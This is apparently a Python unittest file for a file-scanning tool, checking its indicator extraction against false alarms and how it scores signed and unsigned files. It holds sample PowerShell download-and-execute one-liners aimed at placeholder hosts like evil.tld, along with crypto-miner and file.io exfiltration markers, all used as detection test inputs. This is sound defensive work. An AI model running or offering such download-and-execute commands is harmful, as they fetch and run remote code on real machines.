"""Ложные тревоги (Vorobix 1.4.2, 30.12.2026) и то, что настоящие признаки по-прежнему ловятся.

    python3 -m unittest discover -s security/filecheck/tests
"""
import sys
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent / "app"))
import iocs   # noqa: E402
import score  # noqa: E402

SIGNED = {"signed": True, "valid": True, "signer": "VideoLAN"}


def cats(text):
    return {m["cat"] for m in iocs.extract(text)["markers"]}


def node(i, parent, path, findings=(), **kw):
    return dict(id=i, parent=parent, path=path, name=path or "a.7z", type=kw.pop("type", "PE32+ executable"),
                sha256=str(i), findings=[dict(f, explain="", evidence=[]) for f in findings], **kw)


def report(*nodes):
    top = node(0, None, "", type="7-zip archive data")
    return score.finalize({"sha256": "0", "files": [top, *nodes]})


def f(cat, points, title="x"):
    return {"cat": cat, "points": points, "title": title}


class Strings(unittest.TestCase):
    def test_inno_setup_names_are_not_a_miner(self):
        self.assertNotIn("miner", cats("RandomXorStartOffset\nRandomXorFirstSlice\n"))

    def test_real_miners(self):
        for s in ("RandomX", "randomx_create_vm", "rx/0 randomx algo", "xmrig 6.21"):
            self.assertIn("miner", cats(s + "\n"), s)

    def test_random_letters_are_not_a_downloader(self):
        self.assertNotIn("dlexec", cats("q+Iwr#\nx;IeX~\n"))

    def test_real_downloaders(self):
        for s in ("iwr https://evil.tld/a.ps1 | iex", "iwr -useb evil.tld/a|iex", "iex (iwr 'http://x.tld/a')",
                  "IEX(New-Object Net.WebClient).DownloadString('http://x')", "$c = iwr $u; iex $c",
                  "iwr evil.tld/a.ps1 -OutFile a.exe; Start-Process a.exe",
                  "Invoke-WebRequest http://x | Invoke-Expression"):
            self.assertIn("dlexec", cats(s), s)

    def test_file_io(self):
        self.assertNotIn("exfil", cats("qt.core.qrandomaccessasyncfile.ioring"))
        for s in ("https://file.io/abc", "https://www.file.io", "POST file.io"):
            self.assertIn("exfil", cats(s), s)


class Score(unittest.TestCase):
    def test_signed_library_hints_do_not_count(self):
        r = report(node(1, 0, "libmod_plugin.dll", [f("capa", 5), f("pe-api", 10), f("clamav-pua", 25)],
                        signature=SIGNED, clamav="PUA.Win.Packer.AsylumMusicFile-1"))
        self.assertEqual(r["score"], 0)
        self.assertEqual(r["verdict"], "unknown")      # архив сам не подписан — «Чисто» не ставим

    def test_unsigned_hints_still_count(self):
        r = report(node(1, 0, "a.dll", [f("pe-api", 10), f("clamav-pua", 25)], signature={"valid": False}))
        self.assertEqual(r["score"], 35)

    def test_signature_does_not_excuse_strong_findings(self):
        for x, verdict in ((f("clamav", 100), "danger"), (f("yara", 60), "danger"), (f("capa", 25), None),
                           (f("str-telegram", 25), None), (f("clamav-pua", 25), None)):
            r = report(node(1, 0, "a.exe", [x], signature=SIGNED, clamav="PUA.Win.Adware.X-1"))
            self.assertGreaterEqual(r["score"], x["points"], x)
            if verdict:
                self.assertEqual(r["verdict"], verdict)

    def test_archive_does_not_repeat_pua_of_its_file(self):
        pua = "PUA.Win.Tool.X-1"
        inner = node(1, 0, "a.exe", [f("clamav-pua", 25)], clamav=pua)
        top = node(0, None, "", [f("clamav-pua", 25)], clamav=pua, type="7-zip archive data")
        r = score.finalize({"sha256": "0", "files": [top, inner]})
        self.assertEqual(r["reasons"][0]["files"], ["a.exe"])
        self.assertEqual(r["score"], 25)


if __name__ == "__main__":
    unittest.main()
